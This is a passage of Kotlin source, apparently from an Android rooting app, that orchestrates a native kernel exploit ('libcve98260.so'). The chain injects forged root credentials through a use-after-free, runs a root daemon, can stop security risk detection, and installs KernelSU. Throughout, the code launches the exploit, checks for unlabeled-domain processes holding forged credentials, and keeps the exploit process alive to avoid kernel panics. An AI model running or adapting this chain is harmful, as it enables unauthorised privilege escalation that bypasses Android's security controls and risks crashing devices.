            startKsudDaemon(ksud, workDir, env, callback)
            val probe1 = suProbe(workDir, env)
            if (!independentSu && suWorks(probe1)) {
                independentSu = true
                callback?.onLog("<b> su became available after ksud daemon start")
            }
            if (probe1.isNotEmpty() && probe1 != probe0) {
                callback?.onLog("<s> independent su (after daemon) => $probe1")
            }
        }
        val ksuLive = moduleLive || independentSu
        callback?.onProgress(stageIndex(Stage.KSU), if (ksuLive) "ok" else "failed")
        callback?.onLog(
            if (ksuLive) {
                "<s> KernelSU ready (module=$moduleLive, independent su=$independentSu)"
            } else {
                "<s> warn: KernelSU not loaded (rc=$rcK, see ${workDir}/ksu_takeover.log)"
            },
        )
        return ksuLive
    }


    private fun baseEnv(workDir: File, ksud: File?): Map<String, String> =
        buildMap {
            put("CVE98260_HOME", workDir.absolutePath)
            put("TMPDIR", workDir.absolutePath)
            put("HOME", workDir.absolutePath)
            put("PATH", "/system/bin:/vendor/bin:/data/local/tmp")
            put("PLANT_FAST", "1")
            put("PC98260_SOCK", socketPath)
            put("PC98260_STOP_FILE", stopFilePath)
            ksud?.let { put("CVE98260_KSUD", it.absolutePath) }
            put("CVE98260_KSU_LOG", File(workDir, "ksu_takeover.log").absolutePath)
        }

    /** Workbench safety plan as env exports; bit0 safe-mode, bit1 stop-riskdetect,
     *  bit2 rmmod-guard. Each native chain reads its own prefix and applies the
     *  three actions in its uid-0 context before KernelSU activation. */
    private fun safetyEnv(prefix: String, mask: Int): Map<String, String> = buildMap {
        put(prefix + "SAFE_FLAG", if (mask and 1 != 0) "1" else "0")
        put(prefix + "STOP_RISKDETECT", if (mask and 2 != 0) "1" else "0")
        put(prefix + "RMMOD_GUARD", if (mask and 4 != 0) "1" else "0")
    }

    private fun applyEnv(pb: ProcessBuilder, env: Map<String, String>) {
        pb.environment().putAll(env)
    }

    private fun writeBlob(stream: java.io.OutputStream, blob: ByteArray?) {
        if (blob == null || blob.isEmpty()) return
        val len = blob.size
        stream.write(
            byteArrayOf(
                (len ushr 24).toByte(),
                (len ushr 16).toByte(),
                (len ushr 8).toByte(),
                len.toByte(),
            ),
        )
        stream.write(blob)
        stream.flush()
    }

    /** 跑完一个子命令（输出追加到统一日志，由 tailer 转发）。 */
    private fun runStep(
        cmd: List<String>,
        workDir: File,
        env: Map<String, String>,
        logFile: File,
        blob: ByteArray?,
        timeoutSec: Long,
    ): Int {
        val pb = ProcessBuilder(cmd)
            .directory(workDir)
            .redirectErrorStream(true)
            .redirectOutput(ProcessBuilder.Redirect.appendTo(logFile))
        applyEnv(pb, env)
        val p = pb.start()
        currentStep = p
        runCatching { writeBlob(p.outputStream, blob) }
        return try {
            if (p.waitFor(timeoutSec, TimeUnit.SECONDS)) p.exitValue() else {
                val label = cmd.firstOrNull() ?: "step"
                Log.w(TAG, "step timed out after ${timeoutSec}s, left alive: $cmd")
                runCatching {
                    logFile.appendText(
                        "<s> warn: $label still running after ${timeoutSec}s; " +
                            "left it alive on purpose (killing native processes can drop the pin " +
                            "on the cred pages and panic the kernel)\n",
                    )
                }
                RC_STEP_TIMEOUT
            }
        } finally {
            currentStep = null
        }
    }

    /** 启动长驻子进程（exploit），不等待。 */
    private fun startProcess(
        cmd: List<String>,
        workDir: File,
        env: Map<String, String>,
        logFile: File,
        blob: ByteArray?,
    ): JavaProcess {
        val pb = ProcessBuilder(cmd)
            .directory(workDir)
            .redirectErrorStream(true)
            .redirectOutput(ProcessBuilder.Redirect.appendTo(logFile))
        applyEnv(pb, env)
        val p = pb.start()
        runCatching { writeBlob(p.outputStream, blob) }
        return p
    }

    /** 跑一个子命令并取回它的输出（用于 su -c id 验证）。 */
    private fun runCapture(
        cmd: List<String>,
        workDir: File,
        env: Map<String, String>,
        timeoutSec: Long,
    ): String {
        val out = File(workDir, "verify.out").apply { delete() }
        val pb = ProcessBuilder(cmd)
            .directory(workDir)
            .redirectErrorStream(true)
            .redirectOutput(out)
        applyEnv(pb, env)
        val p = pb.start()
        runCatching { p.outputStream.close() }
        if (!p.waitFor(timeoutSec, TimeUnit.SECONDS))
            Log.w(TAG, "capture timed out after ${timeoutSec}s, left alive: $cmd")
        return runCatching { out.readText() }.getOrDefault("")
    }


    /**
     * KSU 接管成功后的安全退场（safe release）。
     *
     * 背景：KSU 接管成功后，root 能力已由 KernelSU 提供，exploit 原生进程
     * （它持有被占住的页面，并 fork 出了 rootd）就没有继续驻留的必要。
     * 原生侧新增了 "rootd-stop" 子命令：它让 rootd 优雅退出并删除 socket 文件，
     * cred 子进程与 exploit 父进程随后会自行退出。
     *
     * 本函数整体是非致命的：任何异常都不能让已经成功的 KSU 接管变成整轮失败，
     * 因此全部包在 runCatching 里，失败只记日志。
     */
    private fun safeRelease(
        nativeLib: File,
        workDir: File,
        env: Map<String, String>,
        logFile: File,
        profileBlob: ByteArray?,
        ksud: File?,
        callback: ICve98260Callback?,
    ) {
        runCatching {
            val independentRoot = probeIndependentRoot(workDir, env, callback)

            val rc = runStep(
                listOf(nativeLib.absolutePath, "rootd-stop"),
                workDir, env, logFile, profileBlob, ROOTD_STOP_TIMEOUT_SEC,
            )
            if (rc == 0) {
                callback?.onLog("<b> rootd stop confirmed (rc=0)")
            } else {
                callback?.onLog("<s> warn: rootd stop not confirmed rc=$rc")
            }

            //
            //
            //
            //
            //
            val stillBorrowing = scanBorrowedCredHolders(workDir, env, independentRoot, ksud, callback)

            //
            val exited = if (rc == 0 && independentRoot && !stillBorrowing) {
                exploitProcess?.waitFor(EXPLOIT_EXIT_TIMEOUT_SEC, TimeUnit.SECONDS) == true
            } else {
                false
            }
            if (exited) {
                callback?.onLog("<b> exploit process exited, no residual libcve98260.so")
            } else {
                val why = when {
                    rc != 0 -> "rootd stop not confirmed"
                    !independentRoot -> "no independent root channel"
                    stillBorrowing -> "procs still on the borrowed cred"
                    else -> "exploit process still alive after ${EXPLOIT_EXIT_TIMEOUT_SEC}s"
                }
                callback?.onLog(
                    "<s> warn: native process stays resident ($why); " +
                        "leaving it alive is safer than freeing the borrowed cred",
                )
            }

            val residual = residualNativePids()
            callback?.onLog(
                "<s> residual check: ${residual.size} process(es) [${residual.joinToString(",")}]"
            )
            if (residual.isEmpty()) {
                callback?.onLog("<b> no residual libcve98260.so process, native retired")
            } else {
                callback?.onLog(
                    "<s> warn: native residue remains; borrowed cred page kept alive " +
                        "(safer than freeing it)"
                )
            }
        }.onFailure {
            Log.w(TAG, "safe release failed", it)
            runCatching { callback?.onLog("<s> warn: safe release failed: ${it.message}") }
        }
    }

    /**
     * R1：safeRelease (1) 段——探测「独立 root 通道」（从 [safeRelease] 抽出，仅搬家）。
     *
     * 判据：KSU 的 su 必须落在正规 KSU 域（u:r:ksu:s0）并拿到 uid=0，说明 root
     * 能力已由内核模块正规提供，不再依赖我们的临时通道。rootd 通道给出的 context
     * 是 u:object_r:unlabeled:s0（注入伪造 cred 的产物），据此可区分两条路径。
     */
    private fun probeIndependentRoot(
        workDir: File,
        env: Map<String, String>,
        callback: ICve98260Callback?,
    ): Boolean {
        val suOut = runCatching {
            runCapture(
                listOf("/system/bin/sh", "-c", "su -c id"),
                workDir, env, VERIFY_TIMEOUT_SEC,
            ).trim()
        }.getOrDefault("")
        callback?.onLog("<s> evidence: independent su => ${suOut.ifEmpty { "<empty>" }}")
        val independentRoot = suOut.contains("uid=0(root)") &&
            suOut.contains("context=u:r:ksu:s0")
        if (independentRoot) {
            callback?.onLog("<b> independent root channel available (u:r:ksu:s0)")
        } else {
            callback?.onLog(
                "<s> warn: no independent root channel in a regular KSU domain; " +
                    "keeping native process resident",
            )
        }
        return independentRoot
    }

    /**
     * R1：safeRelease (3) 段——扫「仍持有伪造 cred」的进程（从 [safeRelease] 抽出）。
     *
     * 优先用 KSU 的 su 以 root 权限扫：shell 域读不到 uid 0 进程的
     * /proc/<pid>/attr/current 时会静默漏报，而漏报会导致错误放行退场。
     * 返回 true 表示仍有进程持有那份伪造 cred（此时绝不能释放页面）。
     */
    private fun scanBorrowedCredHolders(
        workDir: File,
        env: Map<String, String>,
        independentRoot: Boolean,
        ksud: File?,
        callback: ICve98260Callback?,
    ): Boolean {
        Thread.sleep(600)
        val borrowedHolders = if (independentRoot) {
            unlabeledDomainPidsViaRoot(workDir, env)
        } else {
            null
        }
        val holders = borrowedHolders ?: unlabeledDomainPidsDirect()
        if (borrowedHolders == null) {
            callback?.onLog(
                "<s> warn: unlabeled-domain scan ran without root; " +
                    "results may under-report (treated conservatively)",
            )
        }
        val allDaemons = ksud?.let { ksudDaemonPids(it) }.orEmpty()
        callback?.onLog(
            "<s> evidence: ksud daemons => ${allDaemons.joinToString(",").ifEmpty { "<none>" }} " +
                "; procs on borrowed cred => " +
                holders.joinToString(",").ifEmpty { "none" } +
                if (borrowedHolders != null) " (scanned as root)" else " (shell scan)",
        )
        val stillBorrowing = holders.isNotEmpty()
        if (stillBorrowing) {
            callback?.onLog(
                "<s> warn: ${holders.joinToString(",")} still holds the " +
                    "borrowed cred; not releasing the page (would panic the kernel). " +
                    "Native process stays resident.",
            )
        }
        return stillBorrowing
    }

    /** 扫 /proc 下所有数字目录的 cmdline，统计仍含 "libcve98260.so" 的进程（跳过自己）。 */
    private fun residualNativePids(): List<Int> {
        val self = Process.myPid()
        return runCatching {
            File("/proc").listFiles()
                ?.mapNotNull { it.name.toIntOrNull() }
                .orEmpty()
                .filter { it != self }
                .filter { pid ->
                    val cmdline = runCatching {
                        File("/proc/$pid/cmdline").readBytes().toString(Charsets.UTF_8)
                    }.getOrNull()
                    cmdline != null && cmdline.contains("libcve98260.so")
                }
        }.getOrDefault(emptyList())
    }

    /** 扫 /proc 找仍在运行的 ksud 守护进程。
     *
     *  只按 `ksud` 这个名字匹配，不绑死绝对路径：ksud 启动后可能 re-exec 到
     *  `/data/adb/ksud`（设备版），用 `/data/local/tmp/cve98260-app/ksud` 去精确
     *  匹配会漏检——真机 22:27 那轮就出现过「shell 起得来但 /proc 里找不到」，
     *  到底是没起来还是没认出来，旧实现无法区分。 */
    private fun ksudDaemonPids(ksud: File): List<Int> {
        val self = Process.myPid()
        return runCatching {
            File("/proc").listFiles()
                ?.mapNotNull { it.name.toIntOrNull() }
                .orEmpty()
                .filter { it != self }
                .filter { pid ->
                    val cmdline = runCatching {
                        File("/proc/$pid/cmdline").readBytes().toString(Charsets.UTF_8)
                    }.getOrNull() ?: return@filter false
                    cmdline.contains("ksud") &&
                        !cmdline.contains("ksu_takeover.sh") &&
                        !cmdline.contains("libcve98260") &&
                        !cmdline.contains("cve98260-app/ksud.log")
                }
        }.getOrDefault(emptyList())
    }

    /**
     * 判断某个进程持有的是"借来的伪造 cred"还是内核正规 cred。
     *
     * 判据用 SELinux 上下文：注入伪造 cred 的进程落在 unlabeled 域
     * （真机日志里 rootd 通道的 `context=u:object_r:unlabeled:s0` 即此特征），
     * 而持有正规 cred 的进程落在它自己的域里（如 KSU 的 u:r:ksu:s0）。
     *
     * 这是可验证的证据，不是猜测——父进程释放被 UAF 回收的页之前，必须确认
     * 没有进程还停留在 unlabeled 域持有那份伪造 cred。
     *
     * 读取失败时一律按"持有伪造 cred"处理：读不到就无法证明安全，而放行退场
     * 的代价是 kernel panic。失败必须偏向保守的一侧。
     */
    private fun holdsBorrowedCred(pid: Int): Boolean =
        runCatching {
            val ctx = File("/proc/$pid/attr/current").readText().trim()
            ctx.isNotEmpty() && ctx.contains("unlabeled")
        }.getOrDefault(true)

    /** 仍在持有伪造 cred 的 ksud 守护 pid 列表。 */
    private fun ksudOnBorrowedCred(ksud: File): List<Int> =
        ksudDaemonPids(ksud).filter { holdsBorrowedCred(it) }

    /**
     * 扫出所有落在 unlabeled 域的进程 pid —— 这些进程持有的都是注入的伪造 cred。
     *
     * 范围不限于 ksud：rootd、cred 子进程、以及 rootd fork 出的任何 uid=0 命令
     * 都算。父进程释放被 UAF 回收的页之前，必须确认这个集合为空。
     *
     * 判据与 holdsBorrowedCred 一致（同一个 SELinux 上下文特征），避免两套
     * 判据出现分歧。
     */
    private fun unlabeledDomainPidsDirect(): List<Int> {
        val self = Process.myPid()
        return runCatching {
            File("/proc").listFiles()
                ?.mapNotNull { it.name.toIntOrNull() }
                .orEmpty()
                .filter { it != self }
                .filter { pid ->
                    val ctx = runCatching {
                        File("/proc/$pid/attr/current").readText().trim()
                    }.getOrNull()
                    ctx != null && ctx.contains("unlabeled")
                }
        }.getOrDefault(emptyList())
    }

    /**
     * 用 KSU 的 su（uid 0）扫 unlabeled 域进程 —— **权威判据**，返回 null 表示扫描不可用。
     *
     * 为什么必须用 root 扫：宿主进程跑在 shell(2000) 域，读 /proc/<uid0>/attr/current
     * 可能被 SELinux 拒绝。旧的直接扫描把"读不到"静默丢掉（getOrNull + null 过滤），
     * 于是会出现「procs on borrowed cred => none」而 cred 子进程其实还活着的假阴性
     * ——真机 21:45 日志已复现：`[cred] waiting for child 24230 (alive=1) 25 s`
     * 与 `procs on borrowed cred => none` 同时出现。
     *
     * 假阴性的代价是放行退场 → 释放被 UAF 回收的页 → kernel panic，
     * 所以只要 root 通道可用，就必须走这条路径，不能退回 shell 扫描。
     *
     * 用 SCAN_DONE 标记区分「扫完确实为空」与「su 根本没跑起来」：只有看到标记才认结果。
     */
    private fun unlabeledDomainPidsViaRoot(
        workDir: File,
        env: Map<String, String>,
    ): List<Int>? = runCatching {
        val script = File(workDir, "scan-unlabeled.sh")
        script.writeText(
            """
            for d in /proc/[0-9]*; do
              c=${'$'}(cat ${'$'}d/attr/current 2>/dev/null) || continue
              case "${'$'}c" in
                *unlabeled*) echo "U ${'$'}{d#/proc/}" ;;
              esac
            done
            echo SCAN_DONE
            """.trimIndent() + "\n",
        )
        script.setReadable(true, false)
        val out = runCapture(
            listOf("/system/bin/sh", "-c", "su -c 'sh ${script.absolutePath}'"),
            workDir, env, VERIFY_TIMEOUT_SEC,
        )
        if (!out.contains("SCAN_DONE")) {
            null
        } else {
            out.lineSequence()
                .map { it.trim() }
                .filter { it.startsWith("U ") }
                .mapNotNull { it.removePrefix("U ").trim().toIntOrNull() }
                .distinct()
                .toList()
        }
    }.getOrNull()


    /** 跑一次 `su -c id` 并返回原始输出；失败返回空串。 */
    private fun suProbe(workDir: File, env: Map<String, String>): String =
        runCatching {
            runCapture(
                listOf("/system/bin/sh", "-c", "su -c id"),
                workDir, env, VERIFY_TIMEOUT_SEC,
            )
        }.getOrDefault("").trim()

    /**
     * 判据：要么拿到 uid=0(root)，要么上下文落在 KSU 自己的域。
     * KSU 的 su 在某些版本上只回 context 不回 uid，两者取其一即可。
     */
    private fun suWorks(probe: String): Boolean =
        probe.contains("uid=0(root)") || probe.contains("context=u:r:ksu:s0")

    private fun suWorks(workDir: File, env: Map<String, String>): Boolean =
        suWorks(suProbe(workDir, env))

    /**
     * 判据：KernelSU 是否已经是活跃的 root 提供方（方法二 · 2026-10-28）。
     *
     * 通过 `su -c id` 同时拿到 `uid=0(root)` 与 KSU 自己的 SELinux 域
     * (`context=u:r:ksu:s0`) 来确认：root 由内核模块正规授予，而非本进程的临时
     * rootd 通道（unlabeled 域）。用于在「上一轮残留进程」护栏前做短路——既然内核
     * 已稳定提供 root，就不必再对已被钉住的页二次注入（会徒增 panic 风险）。
     *
     * 与 safeRelease 的 independentRoot 判据保持一致（两者皆需 uid + ksu 域）。
     */
    private fun ksuRootLive(workDir: File, env: Map<String, String>): Boolean {
        val probe = suProbe(workDir, env)
        return probe.contains("uid=0(root)") && probe.contains("context=u:r:ksu:s0")
    }

    /** 取 JavaProcess 的 pid：API 33+ 有 Process.pid()，更低版本走实现类私有字段。 */
    private fun processPid(proc: JavaProcess): Int? = runCatching {
        proc.javaClass.getMethod("pid").invoke(proc) as? Int
    }.recoverCatching {
        proc.javaClass.getDeclaredField("pid")
            .apply { isAccessible = true }
            .get(proc) as? Int
    }.getOrNull()

    /**
     * 由宿主（shell, uid 2000）启动 ksud 守护，与 PC 参考实现 run.py:572 一致：
     * `nohup /data/local/tmp/ksud >/dev/null 2>&1 &`。
     *
     * 关键点：**绝不能在 rootd 内启动**。rootd 以 uid 0 + 注入的伪造 cred 运行
     * （SELinux u:object_r:unlabeled:s0），在它里面起的守护会继承那份 cred；
     * 而那份 cred 躺在内核已释放的页里，守护从此不可杀、且任何页回收都会踩空。
     * PC 端从头到尾都是让 adb shell 去起 ksud，所以它的守护是正常 cred。
     */
    private fun startKsudDaemon(
        ksud: File?,
        workDir: File,
        env: Map<String, String>,
        callback: ICve98260Callback?,
    ) {
        if (ksud == null) {
            callback?.onLog("<s> warn: ksud path unknown, daemon not started")
            return
        }
        if (ksudDaemonPids(ksud).isNotEmpty()) {
            callback?.onLog("<s> ksud daemon already running")
            return
        }
        val ksudLog = File(workDir, "ksud.log")
        val started = runCatching {
            val pb = ProcessBuilder(
                "/system/bin/sh", "-c",
                "nohup ${ksud.absolutePath} > ${ksudLog.absolutePath} 2>&1 &",
            )
            pb.directory(workDir)
            applyEnv(pb, env)
            pb.redirectErrorStream(true)
            pb.start()
            true
        }.getOrDefault(false)
        Thread.sleep(1000)
        val pids = ksudDaemonPids(ksud)
        callback?.onLog(
            when {
                pids.isNotEmpty() ->
                    "<b> ksud daemon started with normal shell cred (pid=${pids.joinToString(",")})"
                started -> {
                    val tail = runCatching {
                        ksudLog.readLines().filter { it.isNotBlank() }.takeLast(3)
                            .joinToString(" | ")
                    }.getOrDefault("")
                    "<s> warn: ksud daemon not visible in /proc" +
                        (if (tail.isNotEmpty()) "; ksud said: $tail"
                         else "; ksud.log is empty (it exited before printing anything)")
                }
                else ->
                    "<s> warn: failed to spawn ksud daemon"
            },
        )
    }

    /**
     * best-effort 把 exploit 父进程的 oom_score_adj 调到 -1000。
     *
     * 父进程持有被占住的页面；一旦被 LMK 或厂商冻结机制回收，页面释放而
     * ksud 仍引用悬空 cred，数分钟后就会 panic（自动重启）。
     *
     * 注入的 cred 只改了 uid/gid、没有提升 capabilities，所以这里很可能被
     * EACCES 拒绝——只回读并记录，绝不影响主链路。
     */
    private fun recordOomScoreAdj(pid: Int?, callback: ICve98260Callback?) {
        if (pid == null) {
            callback?.onLog("<s> oom_score_adj: pid unknown, skipped")
            return
        }
        val f = File("/proc/$pid/oom_score_adj")
        val ok = runCatching { f.writeText("-1000") }.isSuccess
        val now = runCatching { f.readText().trim() }.getOrDefault("?")
        callback?.onLog(
            "<s> oom_score_adj(pid=$pid): write=" + (if (ok) "ok" else "denied") + ", now=$now",
        )
    }


    private fun readResult(workDir: File, name: String): String? {
        val f = File(workDir, name)
        if (!f.isFile) return null
        val v = runCatching { f.readText().trim() }.getOrNull() ?: return null
        return v.takeIf { HEX_RE.matches(it) }
    }

    /**
     * 只删 socket / stop 文件，**绝不对任何进程发信号**。
     *
     * 历史教训（真机 22:11 一轮，设备关机）：这里原来会扫 cmdline 含
     * libcve98260.so 的进程并 sendSignal(9)。注释当时写的是"对 uid 0 本身就是
     * EPERM，保留无害" —— 但上一轮的**父进程是 uid 2000**，与本服务同 uid，
     * SIGKILL 完全成功。而父进程正是钉住那批被 UAF 回收的页的进程：杀掉它，
     * 页被提前释放，仍持有伪造 cred 的进程（cred 子进程、经 rootd 拉起的 ksud）
     * 随后踩到悬空指针 → kernel panic → 设备重启。
     *
     * 残留进程现在由 runChain 的 [4] 前置检查处理：发现残留直接中止并提示重启。
     *
     * 返回删除失败的个数。此前用 `runCatching { delete() }` 吞掉了一切失败，于是
     * 日志里 "cleaning up stale sockets" 永远成立；真机 22:50 实测工作目录里积了
     * 14 个 `root-*.sock`，全都没被删掉 —— SELinux Enforcing 下 shell 域 unlink 一个
     * unlabeled socket 会被拒绝。删除失败本身无害（每轮 socket 名唯一，不会串轮），
     * 但日志不得谎报，故把失败数交给调用方上报。
     */
    private fun cleanupStale(workDir: File): Int {
        val targets = mutableListOf(File(ROOT_SOCK), File(workDir, "rootd.stop"))
        runCatching {
            workDir.listFiles()
                ?.filter {
                    it.name.startsWith("root-") &&
                        (it.name.endsWith(".sock") || it.name.endsWith(".stop"))
                }
                ?.let { targets.addAll(it) }
        }
        var failed = 0
        for (f in targets) {
            if (!runCatching { f.delete() }.getOrDefault(false)) failed++
        }
        return failed
    }

    /** 参考实现 run.py 的 wait_idle：runnable <= 10 才注入。 */
    private fun waitIdle() {
        val deadline = System.currentTimeMillis() + 24_000
        while (System.currentTimeMillis() < deadline) {
            if (stopRequested) return
            val txt = runCatching { File("/proc/loadavg").readText() }.getOrNull() ?: return
            val fields = txt.trim().split(Regex("\\s+"))
            val runnable = fields.getOrNull(3)
                ?.let { Regex("(\\d+)/(\\d+)").find(it) }
                ?.groupValues?.get(1)?.toIntOrNull()
            if (runnable != null && runnable <= 10) return
            Thread.sleep(3000)
        }
    }

    private fun waitForRootd(logFile: File, timeoutMs: Long): Boolean {
        val deadline = System.currentTimeMillis() + timeoutMs
        while (System.currentTimeMillis() < deadline) {
            if (stopRequested) return false
            if (tailContains(logFile, ROOTD_MARKER)) return true
            if (tailContains(logFile, "cred escalation not effective") ||
                tailContains(logFile, "binding failed") ||
                tailContains(logFile, "listen failed")
            ) {
                return false
            }
            Thread.sleep(400)
        }
        return false
    }

    private fun tailContains(file: File, needle: String): Boolean {
        val len = file.length()
        if (len <= 0L) return false
        val from = (len - TAIL_SCAN_MAX).coerceAtLeast(0L)
        val n = (len - from).toInt()
        val buf = ByteArray(n)
        runCatching {
            RandomAccessFile(file, "r").use { h ->
                h.seek(from)
                var got = 0
                while (got < n) {
                    val r = h.read(buf, got, n - got)
                    if (r <= 0) break
                    got += r
                }
            }
        }.getOrElse { return false }
        return String(buf, Charsets.UTF_8).contains(needle)
    }

    private fun modulesHasKernelsu(): Boolean =
        runCatching {
            File("/proc/modules").readText().contains("kernelsu", ignoreCase = true)
        }.getOrDefault(false)

    /**
     * Stage only the exact manager selected in the assistant workbench. Do not
     * scan installed packages or use a bundled executable: a different
     * KernelSU fork must never replace the user's selection.
     */
    private fun resolveKsud(
        managerPackage: String,
        selectedPath: String,
        callback: ICve98260Callback?,
    ): File? {
        // Never let a previous run's staged binary become an implicit fallback.
        runCatching { File(KsudStage.TARGET).delete() }
        if (managerPackage.isBlank()) {
            callback?.onLog("<s> error: no Root manager selected in the workbench")
            return null
        }
        if (selectedPath.isBlank()) {
            callback?.onLog(
                "<s> error: selected Root manager [$managerPackage] has no ksud path; " +
                    "fallback managers and bundled ksud are disabled",
            )
            return null
        }

        val source = File(selectedPath)
        val staged = runCatching {
            require(source.isFile && source.canRead()) {
                "selected manager ksud is not readable: ${source.absolutePath}"
            }
            val target = File(KsudStage.TARGET)
            source.copyTo(target, overwrite = true)
            require(target.length() > 0L) { "selected manager ksud is empty" }
            target.setExecutable(true, false)
            target
        }.onFailure {
            callback?.onLog(
                "<s> error: selected manager [$managerPackage] ksud could not be staged: " +
                    (it.message ?: it.javaClass.simpleName),
            )
        }.getOrNull()
        if (staged == null) return null

        callback?.onLog(
            "<s> ksud staged from selected manager [$managerPackage]: " +
                "${staged.absolutePath} (source=${source.absolutePath}, size=${staged.length()})",
        )
        return staged
    }


    /**
     * 日志文件 tailer：把原生 stdout 逐行回传，状态行转 onProgress。
     * 按字节缓冲 + 整行 UTF-8 解码（原生日志含中文，逐字节转 Char 会乱码）。
     */
    private fun relayLog(logFile: File, callback: ICve98260Callback?) {
        var offset = 0L
        val carry = ByteArrayOutputStream()
        val buf = ByteArray(16384)

        fun emitLine(raw: ByteArray) {
            val line = String(raw, Charsets.UTF_8)
            if (line.isEmpty()) return
            if (line.startsWith(STATUS_MARKER)) {
                val parts = line.removePrefix(STATUS_MARKER).trim().split(' ')
                if (parts.size >= 2) callback?.onProgress(stageIndex(parts[0]), parts[1])
            } else {
                callback?.onLog(line)
            }
        }

        while (!Thread.currentThread().isInterrupted) {
            try {
                if (logFile.isFile) {
                    RandomAccessFile(logFile, "r").use { h ->
                        val len = h.length()
                        if (offset > len) {
                            offset = 0L
                            carry.reset()
                        }
                        if (len > offset) {
                            h.seek(offset)
                            var remaining = len - offset
                            while (remaining > 0) {
                                val want = minOf(buf.size.toLong(), remaining).toInt()
                                val n = h.read(buf, 0, want)
                                if (n <= 0) break
                                offset += n
                                remaining -= n
                                var start = 0
                                for (i in 0 until n) {
                                    if (buf[i] == '\n'.code.toByte()) {
                                        carry.write(buf, start, i - start)
                                        emitLine(carry.toByteArray())
                                        carry.reset()
                                        start = i + 1
                                    }
                                }
                                if (start < n) carry.write(buf, start, n - start)
                            }
                        }
                    }
                }
                Thread.sleep(120)
            } catch (_: InterruptedException) {
                Thread.currentThread().interrupt()
                return
            } catch (_: Exception) {
                runCatching { Thread.sleep(150) }
            }
        }
    }


    override fun getKernelRelease(): String =
        runCatching { System.getProperty("os.version") ?: "unknown" }.getOrDefault("unknown")

    override fun isShizukuReady(): Boolean = PrivilegeGate.checkService().ok

    /** 注入前的用户停止：此时没有任何进程钉住 cred 页，干净中止。 */
    private fun stopped(callback: ICve98260Callback?): Int {
        callback?.onLog("<s> stopped by user request")
        return 6
    }

    /** 注入后的用户停止：控制流结束，原生 holder 绝不可杀，诚实告知常驻。 */
    private fun stoppedAfterInjection(callback: ICve98260Callback?): Int {
        callback?.onLog("<s> stopped by user request")
        callback?.onLog(
            "<s> injection already started: the page holder cannot be killed safely " +
                "(kill = kernel panic); native processes stay resident in background " +
                "(reboot to clean, or the next run reuses them)",
        )
        return 6
    }

    /** 部署所有模式共用的工作台安全脚本；null = 诚实跳过（绝不影响提权判定）。 */
    private fun stageSafetyScript(dir: File, callback: ICve98260Callback?): File? {
        val target = File(dir, "yh_safety.sh")
        val ok = runCatching {
            context.assets.open("workbench/yh_safety.sh").use { input ->
                target.outputStream().use { input.copyTo(it) }
            }
            target.setExecutable(true, false)
            target.setReadable(true, false)
            target.length() > 0L
        }.getOrDefault(false)
        if (!ok) callback?.onLog("<s> warn: workbench safety script staging failed; safety settings skipped")
        return if (ok) target else null
    }

    override fun destroy() {
        if (!running.get()) {
            runCatching { exploitProcess?.destroy() }
            kotlin.system.exitProcess(0)
        }
        // P1：运行中的链路在下一个阶段边界/等待循环观察到停止请求。注入前的
        // 标定步骤只是 trace_pipe 读取父进程（capture 子进程随管道关闭自行退出），
        // 可以安全杀掉；注入后 holder 钉住被回收的 cred 页，绝不对原生进程发信号。
        stopRequested = true
        if (!injectionStarted) {
            runCatching { currentStep?.destroy() }
        }
    }
}
